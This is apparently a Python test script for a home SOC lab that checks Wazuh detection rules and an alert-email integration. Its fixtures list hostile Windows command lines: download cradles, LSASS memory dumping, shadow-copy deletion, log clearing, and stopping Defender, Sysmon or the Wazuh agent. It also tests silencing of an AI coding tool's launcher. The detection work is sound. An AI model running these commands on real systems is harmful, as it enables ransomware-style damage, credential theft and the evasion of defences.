"""Offline checks for the Home SOC Lab repo. Run:  python tests/check_repo.py

* every XML config parses (Wazuh rule files have several roots, so they are
  wrapped in a dummy root first)
* rule IDs are unique and inside 100500-100599
* every pcre2 pattern in the rules compiles (Python re is close enough to
  catch typos)
* rule regex behaviour, incl. byte-mode (non-UTF) pcre2 for the Unicode dashes
* the email integration builds an alert email, sends it to a fake SMTP
  server, throttles a repeat (never level 13+), keeps alerts whose send
  failed, spools digest entries, flushes the digest and retries a crashed batch

Uses only the standard library; writes nothing outside a temp folder.
"""

import importlib.util
import json
import os
import re
import smtplib
import sys
import tempfile
import xml.etree.ElementTree as ET
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
failures = []
# Some messages contain Unicode dashes; a Windows console (cp1252) can't print them.
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(errors="backslashreplace")


def check(cond, msg):
    print(("ok   " if cond else "FAIL ") + msg)
    if not cond:
        failures.append(msg)


# ------------------------------------------------------------------ XML files
def parse_multi_root(path):
    text = path.read_text(encoding="utf-8")
    return ET.fromstring(f"<root>{text}</root>")


for rel in ["wazuh/rules/local_rules.xml", "wazuh/shared/default/agent.conf",
            "wazuh/manager/ossec-integrations.xml", "endpoint/sysmon/sysmonconfig.xml"]:
    try:
        parse_multi_root(ROOT / rel)
        check(True, f"{rel} is well-formed XML")
    except ET.ParseError as exc:
        check(False, f"{rel} XML error: {exc}")

rules = parse_multi_root(ROOT / "wazuh/rules/local_rules.xml").iter("rule")
ids, seen_ids = [], set()
for rule in rules:
    rid = int(rule.get("id"))
    ids.append(rid)
    for parent in rule.iter("if_sid"):
        for p in re.split(r"[,\s]+", parent.text.strip()):
            if p.startswith("1005"):
                check(int(p) in seen_ids, f"rule {rid}: parent {p} is defined before it")
    seen_ids.add(rid)
    for field in rule.iter("field"):
        if field.get("type") == "pcre2":

            try:
                re.compile(field.text)
            except re.error as exc:
                check(False, f"rule {rid} field {field.get('name')} regex: {exc}")
check(len(ids) == len(set(ids)), f"{len(ids)} rule IDs are unique")
check(all(100500 <= i <= 100599 for i in ids), "rule IDs are in 100500-100599")

# Regex behaviour spot checks (same patterns as the rules)
by_id = {int(r.get("id")): r for r in parse_multi_root(ROOT / "wazuh/rules/local_rules.xml").iter("rule")}


def matches(rid, field, value):
    for f in by_id[rid].iter("field"):
        if f.get("name") == field:
            hit = re.search(f.text, value) is not None
            return (not hit) if f.get("negate") == "yes" else hit
    raise KeyError(field)


check(matches(100501, "win.eventdata.commandLine", "powershell.exe -enc ZQBjAGgAbwAgAHQAZQBzAHQA"), "100501 matches -enc")
check(matches(100501, "win.eventdata.commandLine", "powershell -EncodedCommand ZQBjAGgAbwAgAHQAZQBzAHQA"), "100501 matches -EncodedCommand")
check(not matches(100501, "win.eventdata.commandLine", "powershell -ExecutionPolicy Bypass -File x.ps1"), "100501 ignores -ExecutionPolicy")
check(matches(100502, "win.eventdata.commandLine", "powershell IEX (New-Object Net.WebClient).DownloadString('http://x')"), "100502 matches download cradle")
check(matches(100504, "win.eventdata.commandLine", "powershell -w hidden -c calc"), "100504 matches -w hidden")
check(not matches(100504, "win.eventdata.commandLine", "powershell -NoProfile -Command Get-Date"), "100504 ignores plain command")
check(matches(100521, "win.eventdata.commandLine", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full"), "100521 matches comsvcs MiniDump")
check(matches(100532, "win.eventdata.commandLine", r"powershell Add-MpPreference -ExclusionPath C:\evil"), "100532 matches Defender exclusion")
check(matches(100534, "win.eventdata.commandLine", "powershell -c Set-MpPreference -DisableRealtimeMonitoring $true"), "100534 matches Defender disable from PowerShell")
check("100506" in by_id[100501].find("if_sid").text and "92032" in by_id[100506].find("if_sid").text, "100501 also chains under 100506 (PowerShell claimed first by built-ins such as 92032 cmd /c)")
check(matches(100540,"win.eventdata.details", r"C:\Users\bob\AppData\Roaming\up.exe"), "100540 matches AppData autorun")
check(matches(100543, "win.eventdata.commandLine", r'schtasks /create /tn x /tr "powershell -c calc" /sc onlogon'), "100543 matches powershell task")
check(not matches(100520, "win.eventdata.sourceImage", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"), "100520 excludes Defender")
check(matches(100520, "win.eventdata.sourceImage", r"C:\Users\bob\Downloads\mimikatz.exe"), "100520 flags unknown process")
check(matches(100550, "win.eventdata.targetFilename", r"C:\\Users\\Boaz\\AppData\\Local\\Temp\\__PSScriptPolicyTest_ab12cd34.x1y.ps1"), "100550 matches the PowerShell policy test file")
check(not matches(100550, "win.eventdata.targetFilename", r"C:\Users\Boaz\AppData\Local\Temp\evil.ps1"), "100550 does not silence other Temp files")
# Wazuh's eventchannel decoder doubles backslashes; rules must match both forms.
check(matches(100520, "win.eventdata.targetImage", r"C:\\Windows\\System32\\lsass.exe"), "100520 matches doubled backslashes")
check(not matches(100520, "win.eventdata.sourceImage", r"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"), "100520 exclusion works with doubled backslashes")
check(matches(100533, "win.eventdata.targetObject", r"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware"), "100533 matches doubled backslashes")

# ---- Phase 4 detections: positive and negative command lines
CMD = "win.eventdata.commandLine"
PHASE4 = {
    100570: (["sc stop Sysmon64", "sc.exe config Sysmon64 start= disabled", "sc delete WazuhSvc", "net stop WazuhSvc",
              "fltmc unload SysmonDrv", "sysmon64 -u force", "cmd /c echo sc stop Sysmon64",
              r"sc \\REXY stop Sysmon64", "powershell -c Stop-Service -Name WazuhSvc -Force"],
             ["sc query Sysmon64", "sc stop Spooler", "fltmc filters", "sysmon64 -c config.xml", "net start WazuhSvc"]),
    100575: (["vssadmin delete shadows /all /quiet", "vssadmin.exe Delete Shadows /For=C:", "wmic shadowcopy delete",
              "wmic /namespace:\\\\root\\cimv2 path win32_shadowcopy where x shadowcopy delete",
              "wbadmin delete catalog -quiet", "bcdedit /set {default} recoveryenabled No",
              "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
              "powershell Get-WmiObject Win32_ShadowCopy | Remove-WmiObject"],
             ["vssadmin list shadows", "wbadmin start backup", "bcdedit /enum", "wmic shadowcopy list"]),
    100576: (["wevtutil cl Security", "wevtutil.exe clear-log System", "powershell Clear-EventLog -LogName Application",
              "powershell Remove-EventLog -LogName HomeSocTest"],
             ["wevtutil qe Security /c:5", "wevtutil sl Microsoft-Windows-PowerShell/Operational /ms:67108864",
              "powershell Get-EventLog -LogName System -Newest 5"]),
    100580: (["certutil -urlcache -split -f http://example.com/x.txt x.txt", "certutil.exe /urlcache /f https://e.x/a a",
              "certutil -verifyctl -split -f http://example.com/x", "mshta http://example.com/a.hta",
              'mshta "javascript:a=1;close()"', "mshta.exe vbscript:Execute(\"x\")",
              "regsvr32 /s /n /u /i:http://example.com/a.sct scrobj.dll", "regsvr32.exe /u /n /s scrobj.dll",
              'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)',
              "bitsadmin /transfer job /download /priority high http://e.x/a C:\\Temp\\a.exe"],
             ["certutil -hashfile x.exe SHA256", "certutil -decode a.b64 a.txt", "mshta C:\\Apps\\local.hta",
              "regsvr32 /s C:\\Windows\\System32\\vbscript.dll", "rundll32.exe shell32.dll,Control_RunDLL",
              "bitsadmin /list"]),
}
for rid, (pos, neg) in PHASE4.items():
    for value in pos:
        check(matches(rid, CMD, value), f"{rid} matches {value!r}")
    for value in neg:
        check(not matches(rid, CMD, value), f"{rid} ignores {value!r}")
check(matches(100577, "win.eventdata.scriptBlockText", "Clear-EventLog -LogName Security"), "100577 matches Clear-EventLog in a script block")
check(not matches(100577, "win.eventdata.scriptBlockText", "Get-EventLog -LogName Security -Newest 5"), "100577 ignores Get-EventLog")
check(matches(100571, "win.eventdata.state", "Stopped") and not matches(100571, "win.eventdata.state", "Started"),
      "100571 fires on Sysmon Stopped, not Started")
# 100531: only an ADDED exclusion. The rule used to read the whole message, which also
# names the path when an exclusion is removed (then it is in the old value).
check([f.get("name") for f in by_id[100531].iter("field")] == ["win.eventdata.newValue"],
      "100531 checks only the new value of event 5007")
check(matches(100531, "win.eventdata.newValue", r"HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\x = 0x0"),
      "100531 matches an exclusion in the new value")
check(not matches(100531, "win.eventdata.newValue", r"HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features\\TamperProtection = 0x5"),
      "100531 ignores other Defender settings")
check(all(int(r.get("level")) >= 12 for r in by_id.values() if "sensor_tampering" in "".join(
    (g.text or "") for g in r.iter("group")) or r.get("id") in ("100573", "100574")), "sensor tampering rules are level 12+")

# 100520: exclusions are anchored to the real full path, not just the file name.
SRC = "win.eventdata.sourceImage"
for path in (r"C:\Users\x\svchost.exe", r"C:\Users\bob\Downloads\svchost.exe", r"C:\\Users\\bob\\Downloads\\svchost.exe",
             r"C:\Windows\System32\taskmgr.exe", r"C:\Users\bob\AppData\Local\Microsoft\Windows Defender\x.exe",
             r"C:\Users\bob\ossec-agent\wazuh-agent.exe", r"C:\Temp\Windows\System32\svchost.exe"):
    check(matches(100520, SRC, path), f"100520 flags masqueraded/unknown LSASS opener {path}")
for path in (r"C:\Windows\System32\svchost.exe", r"C:\\Windows\\System32\\svchost.exe", r"C:\Windows\system32\csrss.exe",
             r"C:\Windows\System32\wininit.exe", r"C:\Windows\System32\wbem\WmiPrvSE.exe",
             r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25110.5-0\MsMpEng.exe",
             r"C:\Program Files\Windows Defender\MsMpEng.exe",
             r"C:\Program Files\Windows Defender Advanced Threat Protection\MsSense.exe",
             r"C:\Program Files (x86)\ossec-agent\wazuh-agent.exe", r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"):
    check(not matches(100520, SRC, path), f"100520 excludes the real {path}")

# .gitignore must not hide files in tests/ (test_*.py was ignored everywhere).
import subprocess  # noqa: E402
try:
    ignored = subprocess.run(["git", "-C", str(ROOT), "check-ignore", "-q", "tests/test_example.py"]).returncode == 0
    check(not ignored, "tests/test_example.py is not git-ignored")
    check(subprocess.run(["git", "-C", str(ROOT), "check-ignore", "-q", "test_creds.py"]).returncode == 0,
          "a test_*.py at the repo root is still git-ignored (may hold real credentials)")
except FileNotFoundError:
    print("skip .gitignore check: git not installed")

# ------------------------------------------------------------ email integration
spec = importlib.util.spec_from_file_location("custom_email", ROOT / "wazuh/integrations/custom-email.py")
ce = importlib.util.module_from_spec(spec)
spec.loader.exec_module(ce)

tmp = tempfile.mkdtemp(prefix="homesoc-")
ce.STATE_DIR = os.path.join(tmp, "state")
ce.LOG_FILE = os.path.join(tmp, "integrations.log")

# ---- 100501 and decode_encoded_command share one pattern
RULES_RAW = (ROOT / "wazuh/rules/local_rules.xml").read_bytes()
enc_field = next(f.text for f in by_id[100501].iter("field") if f.get("name") == "win.eventdata.commandLine")
check(enc_field == getattr(ce, "ENCODED_COMMAND_PATTERN", None), "rule 100501 uses exactly ce.ENCODED_COMMAND_PATTERN")
for ch in ("\u2013", "\u2014", "\u2015"):
    check(ch.encode("utf-8") in RULES_RAW, f"local_rules.xml holds U+{ord(ch):04X} as UTF-8 bytes")

B64 = "ZQBjAGgAbwAgAHQAZQBzAHQA"  # "echo test" in UTF-16LE
ENC_POSITIVE = [f"powershell.exe {flag} {B64}" for flag in (
    "-e", "-ec", "-en", "-enc", "-enco", "-EncodedC", "-encodedcom", "-EncodedComman", "-EncodedCommand",
    "/enc", "\u2013enc", "\u2014EncodedCommand", "\u2015e", "\u2013EncodedC")] + [
    f'powershell -enc "{B64}"', f"powershell -enc '{B64}'", f'powershell -enc \\"{B64}\\"',
    f'powershell -NoP \u2014encodedcom "{B64}"',
    f'C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe -nop -w hidden -enc {B64}']
ENC_NEGATIVE = [
    "powershell -ExecutionPolicy Bypass -File x.ps1", "powershell -ep bypass -c Get-Date",
    "powershell -ex Bypass -c Get-Date", "powershell \u2013ExecutionPolicy Bypass -File x.ps1",
    "powershell \u2013ep bypass -File C:\\Scripts\\LongScriptName1234.ps1",
    f"powershell -EncodedCommandX {B64}", "powershell -enc short", "powershell -Command Get-ChildItem C:\\Windows"]


def enc_hit(value, as_bytes=False):
    # Wazuh compiles pcre2 without PCRE2_UTF, i.e. byte by byte: test that mode too.
    if as_bytes:
        return re.search(enc_field.encode("utf-8"), value.encode("utf-8")) is not None
    return re.search(enc_field, value) is not None


for cmd in ENC_POSITIVE:
    check(enc_hit(cmd) and enc_hit(cmd, as_bytes=True), f"100501 matches {cmd!r} (text and byte mode)")
    check(ce.decode_encoded_command(cmd) == "echo test", f"decoder decodes {cmd!r}")
for cmd in ENC_NEGATIVE:
    check(not enc_hit(cmd) and not enc_hit(cmd, as_bytes=True), f"100501 ignores {cmd!r}")
    check(ce.decode_encoded_command(cmd) is None, f"decoder ignores {cmd!r}")
cfg = {"EMAIL_USER": "lab@example.com", "EMAIL_PASS": "x", "EMAIL_TO": "me@example.com",
       "SMTP_HOST": "smtp.example.com", "SMTP_PORT": "587", "ALERT_TIMEZONE": "Asia/Jerusalem",
       "DASHBOARD_URL": "https://10.0.0.1", "THROTTLE_SECONDS": "300"}

msg = ce.build_alert_email(ce.SAMPLE_ALERT, cfg)
text = msg.get_body(("plain",)).get_content()
html = msg.get_body(("html",)).get_content()
check(msg["Subject"] == "[High] Encoded PowerShell command on REXY", f"subject: {msg['Subject']}")
check("echo test" in text and "echo test" in html, "encoded command is decoded in the email")
check("15:00:00" in text, "time shown in local time zone (13:00 UTC -> 15:00 Jerusalem)")
check("attack.mitre.org/techniques/T1059/001/" in html, "MITRE link in HTML")
check("What to do" in html and "WHAT TO DO" in text, "next-step guidance included")

evil = json.loads(json.dumps(ce.SAMPLE_ALERT))
evil["data"]["win"]["eventdata"]["commandLine"] = "<script>alert(1)</script>"
check("<script>" not in ce.build_alert_email(evil, cfg).get_body(("html",)).get_content(), "HTML is escaped")

sent = []


class FakeSMTP:
    def __init__(self, *a, **k): pass
    def __enter__(self): return self
    def __exit__(self, *a): pass
    def starttls(self, context=None): check(context is not None, "STARTTLS uses a verified TLS context")
    def login(self, u, p): pass
    def send_message(self, m): sent.append(m)


alert_file = os.path.join(tmp, "alert.json")
with open(alert_file, "w") as fh:
    json.dump(ce.SAMPLE_ALERT, fh)

with mock.patch.object(smtplib, "SMTP", FakeSMTP), mock.patch.object(ce, "load_env", lambda: dict(cfg)):
    ce.main(["x", alert_file, "", ""])
    ce.main(["x", alert_file, "", ""])  # same rule/agent within 300 s -> throttled
    check(len(sent) == 1, "repeat alert within throttle window is not re-emailed")

    plain = json.loads(json.dumps(ce.SAMPLE_ALERT))
    plain["rule"].update(id="100500", level=3, description="PowerShell started")
    with open(alert_file, "w") as fh:
        json.dump(plain, fh)

    # A spool left over from a previous day is flushed by the next digest call, once.
    os.makedirs(ce.STATE_DIR, exist_ok=True)
    with open(os.path.join(ce.STATE_DIR, "digest-2020-01-01.jsonl"), "w") as fh:
        fh.write(json.dumps({"time": "2020-01-01T09:00:00+02:00", "agent": "REXY", "rule_id": "100500",
                             "command": "powershell.exe", "parent": r"C:\Windows\explorer.exe"}) + "\n")
    for _ in range(3):
        ce.main(["x", alert_file, "", "", "--digest"])
    old = [m for m in sent if m["Subject"] == "[Digest] 1 low-priority events on 2020-01-01"]
    check(len(old) == 1, "previous day's digest sent exactly once")
    check(not any("2020-01-01" in n for n in os.listdir(ce.STATE_DIR)), "previous day's spool removed")

    # Today's spool (1 throttled high alert + 3 PowerShell launches) is sent by the cron flush.
    before = len(sent)
    ce.main(["x", "--flush-digest", "--all"])
    today = sent[before:]
    check(len(today) == 1 and today[0]["Subject"].startswith("[Digest] 4 low-priority events"),
          f"cron flush sends today's digest with 4 events ({[m['Subject'] for m in today]})")
    if today:
        body = today[0].get_body(("plain",)).get_content()
        check("held back by the throttle" in body, "digest mentions throttled alerts")
        check("3x" in body, "identical commands are grouped (3x)")
    leftover = [n for n in os.listdir(ce.STATE_DIR) if n.startswith("digest-")]
    check(leftover == [], f"digest spool cleared after sending ({leftover})")

# QUIET_CLAUDE_TOOLING toggle
tool_alert = json.loads(json.dumps(ce.SAMPLE_ALERT))
tool_alert["rule"].update(id="100504", level=10)
LAUNCHER = ('"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"  -NoProfile -NonInteractive '
            '-ExecutionPolicy Bypass -Command "$__claudeCodeScript = $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT; '
            '$env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT = $null; Invoke-Expression -Command $__claudeCodeScript"')
tool_alert["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER
check(ce.is_claude_tooling(tool_alert), "Claude tooling launch is recognised")
doubled = json.loads(json.dumps(tool_alert))
doubled["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER.replace("\\", "\\\\").replace('"', '\\"')
check(ce.is_claude_tooling(doubled), "Claude launcher recognised with Wazuh's doubled backslashes")
check(not ce.is_claude_tooling(ce.SAMPLE_ALERT), "ordinary alert is not treated as Claude tooling")
spoof = json.loads(json.dumps(tool_alert))
spoof["data"]["win"]["eventdata"]["commandLine"] = LAUNCHER + " ; IEX (iwr http://evil)"
check(not ce.is_claude_tooling(spoof), "launcher text plus extra commands is NOT quietened")
high = json.loads(json.dumps(tool_alert))
high["rule"].update(id="100501", level=12)
check(not ce.is_claude_tooling(high), "level 12 / other rules are never quietened")
sb = json.loads(json.dumps(tool_alert))
sb["rule"].update(id="91809", level=10)
sb["data"]["win"]["eventdata"] = {"scriptBlockText": "IEX $x; trap{exit 1};$env:PSModulePath=$PSHOME+'/Modules';$env:PATH=$PSHOME;"}
check(not ce.is_claude_tooling(sb), "script block that only contains the wrapper text later is NOT quietened")
check(ce.quiet_enabled({"QUIET_CLAUDE_TOOLING": str(int(__import__("time").time()) + 600)}), "quiet with future expiry is on")
check(not ce.quiet_enabled({"QUIET_CLAUDE_TOOLING": "1600000000"}), "quiet with past expiry is off")
with open(alert_file, "w") as fh:
    json.dump(tool_alert, fh)
for quiet, expect_mail in (("true", False), ("false", True)):
    sent.clear()
    ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-q-")
    with mock.patch.object(smtplib, "SMTP", FakeSMTP), \
            mock.patch.object(ce, "load_env", lambda q=quiet: dict(cfg, QUIET_CLAUDE_TOOLING=q)):
        ce.main(["x", alert_file, "", ""])
    check(bool(sent) == expect_mail, f"QUIET_CLAUDE_TOOLING={quiet}: emailed={bool(sent)}")
    if quiet == "true":
        spooled = [n for n in os.listdir(ce.STATE_DIR) if n.startswith("digest-")]
        check(len(spooled) == 1, "quietened alert is kept for the digest")


# ---- "What to do" for the Phase 4 detections
check("ransomware" in (ce.next_step(["T1490"]) or ""), "T1490 alerts get the ransomware next step")
check("cleared event logs" in (ce.next_step(["T1070.001"]) or ""), "T1070 alerts get the log-clearing next step")
check("net user" in (ce.next_step(["T1136.001"]) or ""), "T1136 alerts get the new-account next step")
check("sensor" in (ce.next_step(["T1562.001"], ["sensor_tampering"]) or ""),
      "sensor tampering gets its own next step, not the Defender one")


# ---- SMTP failure: alert goes to the digest, throttle is not armed
class BrokenSMTP(FakeSMTP):
    def login(self, u, p): raise smtplib.SMTPAuthenticationError(535, b"bad credentials")


def run_alert(alert, smtp, conf=None):
    with open(alert_file, "w") as fh:
        json.dump(alert, fh)
    with mock.patch.object(smtplib, "SMTP", smtp), mock.patch.object(ce, "load_env", lambda: dict(conf or cfg)):
        ce.main(["x", alert_file, "", ""])


def throttle_state():
    try:
        with open(os.path.join(ce.STATE_DIR, "throttle.json"), encoding="utf-8") as fh:
            return json.load(fh)
    except OSError:
        return {}


def spooled_entries():
    out = []
    for n in sorted(os.listdir(ce.STATE_DIR)):
        if n.startswith("digest-") and n.endswith(".jsonl"):
            with open(os.path.join(ce.STATE_DIR, n), encoding="utf-8") as fh:
                out += [json.loads(line) for line in fh if line.strip()]
    return out


ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-fail-")
sent.clear()
try:
    run_alert(ce.SAMPLE_ALERT, BrokenSMTP)
    crashed = False
except BaseException as exc:  # noqa: BLE001 - SystemExit included on purpose
    crashed = exc
check(not crashed, f"failed SMTP send does not crash the integration ({crashed!r})")
check(throttle_state() == {}, "failed send does not write the throttle state")
failed = [e for e in spooled_entries() if e.get("send_failed")]
check(len(failed) == 1 and failed[0]["rule_id"] == "100501", "failed alert is spooled with send_failed=true")
check("send failed" in open(ce.LOG_FILE, encoding="utf-8").read(), "failed send is logged")
run_alert(ce.SAMPLE_ALERT, FakeSMTP)
check(len(sent) == 1, "the next identical alert after a failed send is still emailed")
check(len(throttle_state()) == 1, "successful send records the throttle time")
with mock.patch.object(smtplib, "SMTP", FakeSMTP), mock.patch.object(ce, "load_env", lambda: dict(cfg)):
    ce.main(["x", "--flush-digest", "--all"])
dig = sent[-1].get_body(("plain",)).get_content() if len(sent) == 2 else ""
check("FAILED" in sent[-1]["Subject"] if len(sent) == 2 else False, "digest subject flags failed alert emails")
check(dig.find("could not be emailed") != -1 and dig.find("could not be emailed") < dig.find("1x"),
      "failed sends are listed at the top of the digest")
check("FAILED" not in ce.build_digest_email("2020-01-01", [{"time": "2020-01-01T09:00:00+02:00", "agent": "R",
      "rule_id": "100500", "command": "powershell"}], cfg)["Subject"], "digest without failures has a plain subject")

# Missing mail settings is a failed send too (sys.exit used to bypass the spool).
ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-nocfg-")
try:
    run_alert(ce.SAMPLE_ALERT, FakeSMTP, conf={k: v for k, v in cfg.items() if k != "EMAIL_PASS"})
    crashed = False
except BaseException as exc:  # noqa: BLE001
    crashed = exc
check(not crashed and any(e.get("send_failed") for e in spooled_entries()),
      f"missing EMAIL_PASS: alert is spooled as send_failed ({crashed!r})")

# ---- Throttle: never for level >= 13; key includes the payload
ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-thr-")
sent.clear()
crit = json.loads(json.dumps(ce.SAMPLE_ALERT))
crit["rule"].update(id="100510", level=14)
run_alert(crit, FakeSMTP)
run_alert(crit, FakeSMTP)
check(len(sent) == 2, "level 14 alerts are never throttled")
sent.clear()
other = json.loads(json.dumps(ce.SAMPLE_ALERT))
other["data"]["win"]["eventdata"]["commandLine"] = "powershell.exe -enc ZABpAHIAIABDADoAXAA="
run_alert(ce.SAMPLE_ALERT, FakeSMTP)
run_alert(other, FakeSMTP)
run_alert(other, FakeSMTP)
check(len(sent) == 2, "same rule with a different command line still emails; an exact repeat is throttled")
sb1 = {"rule": {"id": "100511", "level": 12}, "agent": {"name": "REXY"},
       "data": {"win": {"eventdata": {"scriptBlockText": "IEX (iwr http://a)"}}}}
sb2 = json.loads(json.dumps(sb1))
sb2["data"]["win"]["eventdata"]["scriptBlockText"] = "IEX (iwr http://b)"
check(ce.throttle_key(sb1) != ce.throttle_key(sb2), "throttle key differs for different script blocks")
check(re.fullmatch(r"REXY\|100511\|[0-9a-f]{12}", ce.throttle_key(sb1) or "") is not None,
      f"throttle key is agent|rule|sha1[:12] ({ce.throttle_key(sb1)})")

# ---- A digest batch left as .sending by a crashed flush is retried, not overwritten
ce.STATE_DIR = tempfile.mkdtemp(prefix="homesoc-crash-")
sent.clear()
line = {"time": "2020-02-02T09:00:00+02:00", "agent": "REXY", "rule_id": "100500", "command": "powershell -c crashed"}
with open(os.path.join(ce.STATE_DIR, "digest-2020-02-02.jsonl.sending"), "w", encoding="utf-8") as fh:
    fh.write(json.dumps(line) + "\n")
with open(os.path.join(ce.STATE_DIR, "digest-2020-02-02.jsonl"), "w", encoding="utf-8") as fh:
    fh.write(json.dumps(dict(line, command="powershell -c newer")) + "\n")
with mock.patch.object(smtplib, "SMTP", FakeSMTP):
    ce.flush_digest(cfg)
body = sent[0].get_body(("plain",)).get_content() if sent else ""
check(len(sent) == 1 and "crashed" in body and "newer" in body,
      "leftover .sending batch is merged back and sent with the new entries")
check(os.listdir(ce.STATE_DIR) == [] or all(not n.startswith("digest-") for n in os.listdir(ce.STATE_DIR)),
      "no digest files left after the retry")

# ---- Deploy safety: scripts/check_parents.sh finds a missing built-in parent
import shutil  # noqa: E402

local_tree = parse_multi_root(ROOT / "wazuh/rules/local_rules.xml")
parent_ids = sorted({p for e in local_tree.iter("if_sid") for p in re.split(r"[,\s]+", e.text.strip())
                     if p and not 100500 <= int(p) <= 100599})
parent_groups = sorted({e.text.strip() for e in local_tree.iter("if_group")})
bash = shutil.which("bash")
if bash:
    def run_check_parents(skip_id=None, skip_group=None):
        d = tempfile.mkdtemp(prefix="homesoc-ruleset-")
        body = "".join(f'<rule id="{i}" level="3"><description>x</description></rule>\n'
                       for i in parent_ids if i != skip_id)
        body += "".join(f'<rule id="9{n:05d}" level="3"><group>{g},</group></rule>\n'
                        for n, g in enumerate(parent_groups) if g != skip_group)
        Path(d, "0001-fake.xml").write_text(f'<group name="fake,">\n{body}</group>\n', encoding="utf-8")
        r = subprocess.run([bash, str(ROOT / "scripts/check_parents.sh"), d.replace("\\", "/"),
                            str(ROOT / "wazuh/rules/local_rules.xml").replace("\\", "/")],
                           capture_output=True, text=True)
        return r.returncode, r.stdout + r.stderr

    rc, out = run_check_parents()
    check(rc == 0, f"check_parents.sh passes when all {len(parent_ids)} ids / {len(parent_groups)} groups exist")
    rc, out = run_check_parents(skip_id=parent_ids[-1])
    check(rc == 1 and f"MISSING if_sid   {parent_ids[-1]}" in out, f"check_parents.sh reports missing if_sid {parent_ids[-1]}")
    rc, out = run_check_parents(skip_group="sysmon_event1")
    check(rc == 1 and "MISSING if_group sysmon_event1" in out, "check_parents.sh reports a missing if_group")
else:
    print("skip check_parents.sh test: bash not installed")
deploy = (ROOT / "scripts/deploy_to_manager.sh").read_text(encoding="utf-8")
check(deploy.find("check_parents.sh") != -1 and deploy.find("check_parents.sh") < deploy.find('if [ "$APPLY" = 0 ]'),
      "deploy runs check_parents.sh before the dry-run exit (so dry run and --apply both check)")
check(re.search(r"verify-agent-conf -f /var/ossec/etc/shared/default/agent.conf[\s\\]*\|\| rollback", deploy) is not None,
      "deploy runs verify-agent-conf on agent.conf and rolls back on failure")
check("wazuh-integratord is running" in deploy and "wazuh-analysisd is running" in deploy,
      "deploy waits for analysisd and integratord after the restart")
check("for id in 61603" not in (ROOT / "docs/upgrade-4.14.md").read_text(encoding="utf-8"),
      "upgrade guide uses check_parents.sh, not a hard-coded ID list")

# ---- Docs and presentation
readme = (ROOT / "README.md").read_text(encoding="utf-8")
spec2 = importlib.util.spec_from_file_location("attack_coverage", ROOT / "tools/attack_coverage.py")
ac = importlib.util.module_from_spec(spec2)
spec2.loader.exec_module(ac)
layer_file = ROOT / "docs/attack-coverage.json"
check(layer_file.exists() and layer_file.read_text(encoding="utf-8") == ac.render(ac.build_layer()),
      "docs/attack-coverage.json matches a fresh run of tools/attack_coverage.py")
check("docs/attack-coverage.json" in readme, "README links the ATT&CK Navigator layer")
for name in ("alert", "digest"):
    check(f"(docs/email-preview-{name}.png)" in readme and (ROOT / f"docs/email-preview-{name}.png").exists(),
          f"README embeds docs/email-preview-{name}.png")
badge = re.search(r"custom%20rules-(\d+)-", readme)
check(badge is not None and int(badge.group(1)) == len(ids), f"rule-count badge says {len(ids)}")
cron_line = next(l for l in (ROOT / "scripts/homesoc-digest.cron").read_text(encoding="utf-8").splitlines()
                 if l and not l.startswith("#"))
readme_cron = re.search(r"echo '(\d+ \d+) \* \* \* docker exec", readme)
check(readme_cron is not None and cron_line.startswith(readme_cron.group(1) + " "),
      "README crontab example and scripts/homesoc-digest.cron use the same time")
reqs = [l for l in (ROOT / "requirements.txt").read_text(encoding="utf-8").splitlines() if l and not l.startswith("#")]
check(bool(reqs) and all(re.fullmatch(r"[A-Za-z0-9_.-]+==[0-9][\w.]*", l) for l in reqs), "requirements.txt pins every version")
agent_head = (ROOT / "endpoint/wazuh-agent/ossec.conf").read_text(encoding="utf-8")[:400]
check("4.14.11" in agent_head, "agent ossec.conf header mentions the running agent version 4.14.11")
lessons = readme[readme.find("## Lessons learned"):] if "## Lessons learned" in readme else ""
check(all(i in lessons for i in ("92032", "92302", "60601", "92213", "logtest")),
      "README Lessons learned covers 92032, 92302, 60601, 92213 and the logtest guard")

# ---- Engine samples (tests/events): offline sanity. tests/logtest.sh runs them for real.
def event_value(event, dotted):
    node = event
    for part in dotted.split("."):
        if not isinstance(node, dict):
            return None
        # Wazuh field names are matched case-insensitively (91802 uses ScriptBlockId)
        node = next((v for k, v in node.items() if k.lower() == part.lower()), None)
    return node if isinstance(node, str) else None


samples = sorted((ROOT / "tests/events").glob("*.json"))
check(bool(samples) and samples[0].name.startswith("000-canary"), "tests/events starts with the canary sample")
covered = set()
for path in samples:
    try:
        s = json.loads(path.read_text(encoding="utf-8"))
    except ValueError as exc:
        check(False, f"{path.name}: invalid JSON ({exc})")
        continue
    want = s.get("expected_rule") or s.get("expected_not_rule")
    check(bool(want) and "event" in s and "origin" in s, f"{path.name}: has expected rule, origin and event")
    rid = int(s.get("expected_rule") or 0)
    if rid in by_id:
        covered.add(rid)
        bad = []
        for f in by_id[rid].iter("field"):
            val = event_value(s["event"], f.get("name"))
            hit = val is not None and (re.search(f.text, val) is not None if f.get("type") == "pcre2" else True)
            if hit == (f.get("negate") == "yes"):
                bad.append(f.get("name"))
        check(not bad, f"{path.name}: satisfies the fields of rule {rid} {bad or ''}")
missing = sorted(set(by_id) - covered)
check(not missing, f"every custom rule has an engine sample in tests/events ({missing or 'all covered'})")

print()
if failures:
